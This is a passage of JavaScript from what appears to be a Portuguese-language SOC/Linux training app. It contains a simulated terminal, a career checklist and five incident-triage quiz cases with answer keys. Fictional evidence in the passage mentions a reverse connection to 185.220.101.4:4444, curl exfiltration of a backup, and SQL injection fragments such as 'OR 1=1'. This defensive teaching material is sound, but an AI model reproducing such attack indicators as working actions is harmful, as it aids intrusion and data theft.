  '/tmp/suspeito.txt': {
    type: 'file', perm: '-rw-rw-rw-', owner: 'www-data',
    content: 'IOC encontrado: conexao reversa agendada para 185.220.101.4:4444'
  }
};

let linuxCwd = '/home/analista';
let linuxHistory = [];
let linuxHistIdx = -1;

function resolveLinuxPath(inputPath) {
  if (!inputPath || inputPath === '~') return '/home/analista';
  let p = inputPath.startsWith('~/') ? '/home/analista/' + inputPath.slice(2) : inputPath;
  const raw = p.startsWith('/') ? p : (linuxCwd === '/' ? '/' + p : linuxCwd + '/' + p);
  const parts = raw.split('/').filter(Boolean);
  const stack = [];
  for (const part of parts) {
    if (part === '.') continue;
    if (part === '..') stack.pop();
    else stack.push(part);
  }
  return '/' + stack.join('/');
}

function updateLinuxPrompt() {
  const short = linuxCwd === '/home/analista' ? '~' : linuxCwd.replace('/home/analista', '~');
  const el = document.getElementById('linuxTermPrompt');
  if (el) el.textContent = `analista@soc-lab:${short}$`;
}

function linuxAppend(text) {
  const out = document.getElementById('linuxTermOutput');
  if (!out) return;
  out.textContent += (out.textContent ? '\n' : '') + text;
  out.scrollTop = out.scrollHeight;
}

function execSingleLinuxCmd(rawCmd, stdin) {
  const tokens = rawCmd.trim().match(/(?:[^\s"']+|"[^"]*"|'[^']*')+/g) || [];
  if (!tokens.length) return '';
  const cmd = tokens[0];
  const args = tokens.slice(1).map(a => a.replace(/^['"]|['"]$/g, ''));

  switch (cmd) {
    case 'help':
      return [
        'Comandos disponíveis neste simulador Linux/SOC:',
        '  pwd, ls, ls -la [pasta], cd [pasta], cat <arquivo>',
        '  head [-n N] <arquivo>, tail [-n N] <arquivo>',
        '  grep <termo> [arquivo], wc -l [arquivo], sort, uniq -c',
        '  find / -name <nome>, chmod <modo> <arquivo>',
        '  whoami, id, uname -a, ps aux, ss -tulnp, ip a',
        '  ping <host>, nslookup <host>, curl -I <url>, clear',
        'Suporta PIPES reais! Ex: grep LOGIN_FALHA /var/log/auth.log | wc -l'
      ].join('\n');
    case 'pwd':
      return linuxCwd;
    case 'whoami':
      return 'analista';
    case 'id':
      return 'uid=1000(analista) gid=1000(analista) groups=1000(analista),27(sudo),112(soc)';
    case 'uname':
      return 'Linux soc-lab 6.8.0-generic #42-Ubuntu SMP x86_64 GNU/Linux';
    case 'cd': {
      const target = resolveLinuxPath(args[0] || '/home/analista');
      const node = LINUX_FS[target];
      if (!node) return `bash: cd: ${args[0]}: Arquivo ou diretório inexistente`;
      if (node.type !== 'dir') return `bash: cd: ${args[0]}: Não é um diretório`;
      linuxCwd = target;
      updateLinuxPrompt();
      return '';
    }
    case 'ls': {
      const longMode = args.some(a => a.startsWith('-') && (a.includes('l') || a.includes('a')));
      const pathArg = args.find(a => !a.startsWith('-'));
      const target = resolveLinuxPath(pathArg || linuxCwd);
      const node = LINUX_FS[target];
      if (!node) return `ls: não foi possível acessar '${pathArg}': Arquivo ou diretório inexistente`;
      if (node.type === 'file') return longMode ? `${node.perm} 1 ${node.owner} ${node.owner} ${node.content.length} ${target.split('/').pop()}` : target.split('/').pop();
      if (!longMode) return node.children.join('  ');
      const lines = ['total ' + node.children.length * 4];
      for (const name of node.children) {
        const childPath = target === '/' ? '/' + name : target + '/' + name;
        const c = LINUX_FS[childPath];
        if (!c) continue;
        if (c.type === 'dir') lines.push(`drwxr-xr-x 2 root root 4096 Fev 02 09:00 ${name}/`);
        else lines.push(`${c.perm} 1 ${c.owner} ${c.owner} ${String(c.content.length).padStart(4, ' ')} Fev 02 09:05 ${name}`);
      }
      return lines.join('\n');
    }
    case 'cat': {
      if (!args[0]) return 'cat: informe um arquivo (ex: cat /home/analista/notas.txt)';
      const target = resolveLinuxPath(args[0]);
      const node = LINUX_FS[target];
      if (!node || node.type !== 'file') return `cat: ${args[0]}: Arquivo não encontrado`;
      return node.content;
    }
    case 'head':
    case 'tail': {
      let n = 5;
      let fileArg = null;
      for (let i = 0; i < args.length; i++) {
        if (args[i] === '-n' && args[i + 1]) { n = parseInt(args[++i], 10) || 5; }
        else if (!args[i].startsWith('-')) fileArg = args[i];
      }
      let src = stdin;
      if (fileArg) {
        const node = LINUX_FS[resolveLinuxPath(fileArg)];
        if (!node || node.type !== 'file') return `${cmd}: ${fileArg}: Arquivo não encontrado`;
        src = node.content;
      }
      if (src == null) return `${cmd}: informe um arquivo ou use pipe (|)`;
      const lines = src.split('\n');
      return (cmd === 'head' ? lines.slice(0, n) : lines.slice(-n)).join('\n');
    }
    case 'grep': {
      const ci = args.includes('-i');
      const cleanArgs = args.filter(a => a !== '-i');
      const pattern = cleanArgs[0];
      const fileArg = cleanArgs[1];
      if (!pattern) return 'grep: uso: grep <termo> [arquivo]';
      let src = stdin;
      if (fileArg) {
        const node = LINUX_FS[resolveLinuxPath(fileArg)];
        if (!node || node.type !== 'file') return `grep: ${fileArg}: Arquivo não encontrado`;
        src = node.content;
      }
      if (src == null) return 'grep: informe um arquivo ou use pipe (|)';
      const needle = ci ? pattern.toLowerCase() : pattern;
      const hits = src.split('\n').filter(l => (ci ? l.toLowerCase() : l).includes(needle));
      return hits.length ? hits.join('\n') : '(nenhuma linha encontrada)';
    }
    case 'wc': {
      let src = stdin;
      const fileArg = args.find(a => !a.startsWith('-'));
      if (fileArg) {
        const node = LINUX_FS[resolveLinuxPath(fileArg)];
        if (!node || node.type !== 'file') return `wc: ${fileArg}: Arquivo não encontrado`;
        src = node.content;
      }
      if (src == null) return 'wc: informe um arquivo ou use pipe (|)';
      const trimmed = src === '(nenhuma linha encontrada)' || !src.trim() ? [] : src.split('\n');
      return String(trimmed.length);
    }
    case 'sort': {
      if (stdin == null) return 'sort: use com pipe (ex: cat arquivo | sort)';
      return stdin.split('\n').sort((a, b) => a.localeCompare(b)).join('\n');
    }
    case 'uniq': {
      if (stdin == null) return 'uniq: use com pipe (ex: sort | uniq -c)';
      const counts = {};
      stdin.split('\n').forEach(l => { counts[l] = (counts[l] || 0) + 1; });
      const withCount = args.includes('-c');
      return Object.entries(counts).map(([k, v]) => (withCount ? `${String(v).padStart(4, ' ')} ${k}` : k)).join('\n');
    }
    case 'find': {
      const nameIdx = args.indexOf('-name');
      const needle = nameIdx >= 0 ? args[nameIdx + 1] : '';
      return Object.keys(LINUX_FS).filter(k => !needle || k.includes(needle)).join('\n');
    }
    case 'chmod': {
      if (args.length < 2) return 'chmod: uso: chmod 700 /opt/scripts/backup.sh';
      const target = resolveLinuxPath(args[1]);
      const node = LINUX_FS[target];
      if (!node || node.type !== 'file') return `chmod: ${args[1]}: Arquivo não encontrado`;
      if (args[0] === '700' || args[0] === '750') node.perm = args[0] === '700' ? '-rwx------' : '-rwxr-x---';
      else if (args[0] === '644') node.perm = '-rw-r--r--';
      else if (args[0] === '755') node.perm = '-rwxr-xr-x';
      return `Permissão de ${target} alterada para ${args[0]} (${node.perm}).`;
    }
    case 'ps':
      return [
        'USER       PID %CPU %MEM COMMAND',
        'root         1  0.0  0.2 /sbin/init',
        'www-data   412  0.4  1.2 nginx: worker process',
        'root       520  0.1  0.5 /usr/sbin/sshd -D',
        'root       888 42.7  3.8 /bin/bash /opt/scripts/backup.sh  <-- [ALTO USO DE CPU / SUSPEITO]',
        'analista  1024  0.0  0.3 -bash'
      ].join('\n');
    case 'ss':
      return [
        'Netid State  Local Address:Port  Process',
        'tcp   LISTEN 0.0.0.0:22          sshd (SSH - ATIVO)',
        'tcp   LISTEN 0.0.0.0:80          nginx (HTTP - ATIVO)',
        'tcp   LISTEN 0.0.0.0:443         nginx (HTTPS - ATIVO)',
        'tcp   LISTEN 127.0.0.1:3306      mysqld (MySQL local - ATIVO)',
        'NOTE: porta 445 (smbd / Servidor de Arquivos) NAO esta escutando!'
      ].join('\n');
    case 'ip':
      return '2: eth0: <BROADCAST,MULTICAST,UP>\n    inet 192.168.1.20/24 brd 192.168.1.255 scope global eth0\n    default via 192.168.1.1 dev eth0';
    case 'ping':
      if (!args[0]) return 'ping: informe um host (ex: ping 8.8.8.8)';
      return `PING ${args[0]} 56(84) bytes of data.\n64 bytes from ${args[0]}: icmp_seq=1 ttl=64 time=1.4 ms\n64 bytes from ${args[0]}: icmp_seq=2 ttl=64 time=1.2 ms\n--- 2 packets transmitted, 2 received, 0% packet loss ---`;
    case 'nslookup':
      return `Server: 8.8.8.8\nAddress: 8.8.8.8#53\n\nName: ${args[0] || 'portal.empresa.local'}\nAddress: 192.168.1.10`;
    case 'curl':
      return [
        'HTTP/2 200 OK',
        'server: nginx/1.24.0',
        'content-type: text/html; charset=utf-8',
        'x-content-type-options: nosniff',
        'strict-transport-security: (AUSENTE - recomendavel ativar HSTS!)',
        'x-frame-options: (AUSENTE - risco de Clickjacking)'
      ].join('\n');
    default:
      return `bash: ${cmd}: comando não encontrado neste simulador. Digite "help".`;
  }
}

function runLinuxCmd(raw) {
  const input = raw.trim();
  if (!input) return;
  if (input === 'clear' || input === 'cls') {
    document.getElementById('linuxTermOutput').textContent = 'Terminal limpo. Digite "help" para ver os comandos disponíveis.';
    return;
  }
  const short = linuxCwd === '/home/analista' ? '~' : linuxCwd.replace('/home/analista', '~');
  linuxAppend(`\nanalista@soc-lab:${short}$ ${input}`);
  const pipeline = input.split('|').map(s => s.trim()).filter(Boolean);
  let output = null;
  for (const step of pipeline) {
    output = execSingleLinuxCmd(step, output);
  }
  if (output) linuxAppend(output);
}

function runLinuxFromInput() {
  const inp = document.getElementById('linuxTermInput');
  if (!inp) return;
  const cmd = inp.value.trim();
  if (!cmd) return;
  linuxHistory.push(cmd);
  linuxHistIdx = linuxHistory.length;
  inp.value = '';
  runLinuxCmd(cmd);
}

function sendCmdToLinuxTerm(cmd) {
  switchTab('parte2');
  setTimeout(() => {
    const box = document.getElementById('linuxTerminalBox');
    if (box) box.scrollIntoView({ behavior: 'smooth', block: 'center' });
    runLinuxCmd(cmd);
  }, 160);
}

const linuxInpEl = document.getElementById('linuxTermInput');
if (linuxInpEl) {
  linuxInpEl.addEventListener('keydown', (e) => {
    if (e.key === 'Enter') runLinuxFromInput();
    if (e.key === 'ArrowUp' && linuxHistory.length) {
      linuxHistIdx = Math.max(0, linuxHistIdx - 1);
      e.target.value = linuxHistory[linuxHistIdx] || '';
      e.preventDefault();
    }
    if (e.key === 'ArrowDown' && linuxHistory.length) {
      linuxHistIdx = Math.min(linuxHistory.length, linuxHistIdx + 1);
      e.target.value = linuxHistory[linuxHistIdx] || '';
      e.preventDefault();
    }
  });
}

/* ---------- 5 CASOS REAIS DE PLANTÃO (PARTE 3) ---------- */
const REAL_CASES = [
  {
    id: 'caso-1', sev: 'ALTA', sevCls: 'sev-alta',
    title: 'Caso Real #1 — Alerta de Brute Force em SSH',
    scenario: 'O SIEM disparou um alerta de múltiplas falhas de login no servidor Linux. Você precisa checar /var/log/auth.log, descobrir o principal IP atacante e confirmar se ele conseguiu entrar (LOGIN_OK).',
    cmds: ['grep LOGIN_FALHA /var/log/auth.log', 'grep LOGIN_FALHA /var/log/auth.log | wc -l', 'grep 185.220.101.4 /var/log/auth.log'],
    opts: [
      'O IP interno 192.168.1.15 é o atacante; reiniciar o roteador.',
      'O IP externo 185.220.101.4 fez 6 tentativas falhas sem LOGIN_OK; salvar evidência, bloquear o IP no firewall e revisar acesso SSH/MFA.',
      'Ignorar o alerta porque não houve erro 500.'
    ],
    ans: 1,
    exp: 'Correto! 185.220.101.4 disparou 6 falhas tentando admin/root/suporte/administrador e NÃO conseguiu entrar. Contenção imediata: bloquear o IP no firewall e manter evidência.'
  },
  {
    id: 'caso-2', sev: 'CRITICA', sevCls: 'sev-crit',
    title: 'Caso Real #2 — Varredura + SQL Injection no Portal Web',
    scenario: 'O site ficou lento e retornou erro 500 para um IP externo. Investigue /var/log/nginx/access.log para separar quem fez varredura de arquivos (404/403) e quem tentou SQL Injection.',
    cmds: ['grep 404 /var/log/nginx/access.log', 'grep UNION /var/log/nginx/access.log', 'grep 185.220.101.4 /var/log/nginx/access.log'],
    opts: [
      '203.0.113.55 fez varredura de caminhos sensíveis (/.env, /wp-login.php) e 185.220.101.4 tentou SQL Injection (OR 1=1 e UNION SELECT). Ação: bloquear IPs no WAF/firewall e corrigir consultas parametrizadas.',
      'Apenas erro normal de navegador da equipe interna.',
      'Mudar a porta do DNS para 80.'
    ],
    ans: 0,
    exp: 'Na mosca! Dois atacantes distintos no mesmo log: scanner automatizado (203.0.113.55) + tentativa ativa de SQLi (185.220.101.4) chegando a gerar HTTP 500.'
  },
  {
    id: 'caso-3', sev: 'CRITICA', sevCls: 'sev-crit',
    title: 'Caso Real #3 — CPU Alta, Script com Permissão 777 e Exfiltração',
    scenario: 'O monitoramento avisou que a CPU do servidor subiu para 42% sozinha. Rode "ps aux" e inspecione /opt/scripts/backup.sh e /tmp/suspeito.txt.',
    cmds: ['ps aux', 'ls -la /opt/scripts', 'cat /opt/scripts/backup.sh', 'cat /tmp/suspeito.txt'],
    opts: [
      'Apenas aumentar a memória RAM do servidor.',
      'backup.sh está com permissão 777 (-rwxrwxrwx) e contém curl exfiltrando backup para 185.220.101.4; conter o host, matar processo/remover exfiltração, corrigir permissão (chmod 700) e trocar credenciais.',
      'Apagar /var/log/auth.log para liberar espaço.'
    ],
    ans: 1,
    exp: 'Excelente triagem! Permissão 777 permitiu alterar um script executado como root para vazar o backup (curl externo) — um incidente crítico clássico!'
  },
  {
    id: 'caso-4', sev: 'ALTA', sevCls: 'sev-alta',
    title: 'Caso Real #4 — E-mail de Phishing no Financeiro',
    scenario: 'Maria do Financeiro encaminhou um e-mail pedindo para "atualizar a senha do banco em 2 horas". Leia /home/analista/evidencias/phishing.eml.',
    cmds: ['cat /home/analista/evidencias/phishing.eml'],
    opts: [
      'Responder ao e-mail pedindo confirmação do gerente.',
      'Phishing confirmado (domínio falso, SPF/DKIM FAIL, link para IP 185.220.101.4 e anexo .pdf.exe); orientar a não clicar, bloquear remetente/IP, checar se ela abriu o anexo e resetar senha se houve clique.',
      'Encaminhar para toda a empresa testar.'
    ],
    ans: 1,
    exp: 'Perfeito! Três sinais claríssimos de phishing: urgência artificial, SPF/DKIM FAIL, URL com IP direto e extensão dupla (.pdf.exe).'
  },
  {
    id: 'caso-5', sev: 'MEDIA', sevCls: 'sev-media',
    title: 'Caso Real #5 — Servidor de Arquivos Fora do Ar (Suporte N1/Infra)',
    scenario: 'Após reinício, ninguém no escritório acessa as pastas compartilhadas (SMB porta 445). Use "ip a", "ss -tulnp" e leia /var/log/sysinfo.log.',
    cmds: ['ip a', 'ss -tulnp', 'cat /var/log/sysinfo.log'],
    opts: [
      'A rede caiu completamente porque o servidor perdeu IP.',
      'A rede está OK (IP 192.168.1.20, SSH/HTTP/HTTPS ativos), mas o serviço smbd (porta 445) está STOPPED por erro de configuração; investigar config do Samba e reiniciar o serviço.',
      'Trocar o cabo de rede de todos os computadores.'
    ],
    ans: 1,
    exp: 'Diagnóstico cirúrgico! Verificando rede + portas abertas + log do sistema, você provou em 30 segundos que o problema é o serviço smbd parado (e não a rede).'
  }
];

function renderRealCases() {
  const wrap = document.getElementById('realCasesContainer');
  if (!wrap) return;
  wrap.innerHTML = REAL_CASES.map(c => {
    const solved = Boolean(state.casesSolved && state.casesSolved[c.id]);
    return `
      <div class="case-card ${solved ? 'solved' : ''}" id="card-${c.id}">
        <div class="case-header">
          <div style="font-weight:700; font-size:0.98rem;">${solved ? '✅ ' : ''}${c.title}</div>
          <span class="sev-badge ${c.sevCls}">${c.sev}</span>
        </div>
        <p style="font-size:0.88rem; color:var(--text-muted); margin-bottom:6px;">${c.scenario}</p>
        <div class="case-cmds">
          ${c.cmds.map(cmd => `<button class="chip" onclick="sendCmdToLinuxTerm('${cmd.replace(/'/g, "\\'")}')">▶ ${escapeHtml(cmd)}</button>`).join('')}
        </div>
        <div class="case-options">
          ${c.opts.map((opt, i) => `<button class="quiz-opt" onclick="answerRealCase('${c.id}', ${i})">${escapeHtml(opt)}</button>`).join('')}
        </div>
        <div class="case-feedback ${solved ? 'show ok' : ''}" id="fb-${c.id}">${solved ? `<strong>Resolvido!</strong> ${escapeHtml(c.exp)}` : ''}</div>
      </div>
    `;
  }).join('');
}

function answerRealCase(caseId, chosen) {
  const c = REAL_CASES.find(x => x.id === caseId);
  const fb = document.getElementById(`fb-${caseId}`);
  const card = document.getElementById(`card-${caseId}`);
  if (chosen === c.ans) {
    const isNew = !(state.casesSolved && state.casesSolved[caseId]);
    if (!state.casesSolved) state.casesSolved = {};
    state.casesSolved[caseId] = true;
    saveState();
    card.classList.add('solved');
    fb.className = 'case-feedback show ok';
    fb.innerHTML = `✅ <strong>Excelente!</strong> ${escapeHtml(c.exp)}`;
    if (isNew) {
      syncProgressUI(true, `+60 XP — ${c.title.split('—')[0].trim()} resolvido!`);
      fireConfetti();
    }
  } else {
    fb.className = 'case-feedback show err';
    fb.innerHTML = '❌ <strong>Ainda não é essa.</strong> Clique nos comandos sugeridos acima para checar os logs no Terminal Integrado e tente novamente!';
  }
}

/* ---------- CHECKLIST FINAL DE CARREIRA (FEVEREIRO 2027) ---------- */
const CAREER_CHECKLIST = [
  { id: 'c-1', text: 'GitHub: todos os scripts Python (01 a 14) enviados com commits claros.' },
  { id: 'c-2', text: 'GitHub: repositório guia-ferias-ti fixado (Pinned) com link do GitHub Pages.' },
  { id: 'c-3', text: 'LinkedIn: post final do Projeto Mini-SIEM CLI (14_mini_siem_triage.py) com print.' },
  { id: 'c-4', text: 'Currículo PDF atualizado destacando Redes N1, SQL, Linux, Python e projetos práticos.' },
  { id: 'c-5', text: 'TryHackMe: pelo menos 3 salas concluídas (Pre Security / Linux Fundamentals).' },
  { id: 'c-6', text: 'Pelo menos 15 candidaturas enviadas (Suporte N1 / Help Desk / Estágio TI / SOC).' }
];

function renderCareerChecklist() {
  const wrap = document.getElementById('careerChecklistContainer');
  if (!wrap) return;
  wrap.innerHTML = CAREER_CHECKLIST.map(item => {
    const checked = Boolean(state.careerChecks && state.careerChecks[item.id]);
    return `
      <label class="career-check-item">
        <input type="checkbox" ${checked ? 'checked' : ''} onchange="toggleCareerCheck('${item.id}', this.checked)" />
        <span style="${checked ? 'text-decoration:line-through;color:var(--text-muted);' : ''}">${item.text}</span>
      </label>
    `;
  }).join('');
}

function toggleCareerCheck(id, checked) {
  if (!state.careerChecks) state.careerChecks = {};
  state.careerChecks[id] = checked;
  saveState();
  renderCareerChecklist();
  syncProgressUI(checked, checked ? '+20 XP — Meta de carreira concluída!' : null);
}

/* =========================================================================
   INICIALIZAÇÃO
   ========================================================================= */
lastRankLevel = getRankForXP(calcXP()).cur.level;
renderRoadmap();
syncProgressUI(false);
setNetVisual('ok');
animatePacketLoop();
startArcadeGame();
setNetScenario('ok');
renderQuizList('redesQuizContainer', REDES_QUIZ);
Object.entries(PY_LESSON_QUIZZES).forEach(([num, qObj]) => renderQuizList(`py-quiz-${num}`, [qObj]));
Object.entries(P2_QUIZZES).forEach(([num, qObj]) => renderQuizList(`p2-quiz-${num}`, [qObj]));
renderQuizList('simuladoContainer', SIMULADO_GERAL, updateSimScore);
renderRealCases();
renderCareerChecklist();
linuxAppend('Bem-vindo ao Terminal Integrado Linux/SOC (Ubuntu 24.04 LTS).\nDigite "help" para ver comandos ou clique em um atalho acima!');
selectSqlChallenge(1);
updateTimerDisplay();
switchTab(state.activeTab || 'overview');
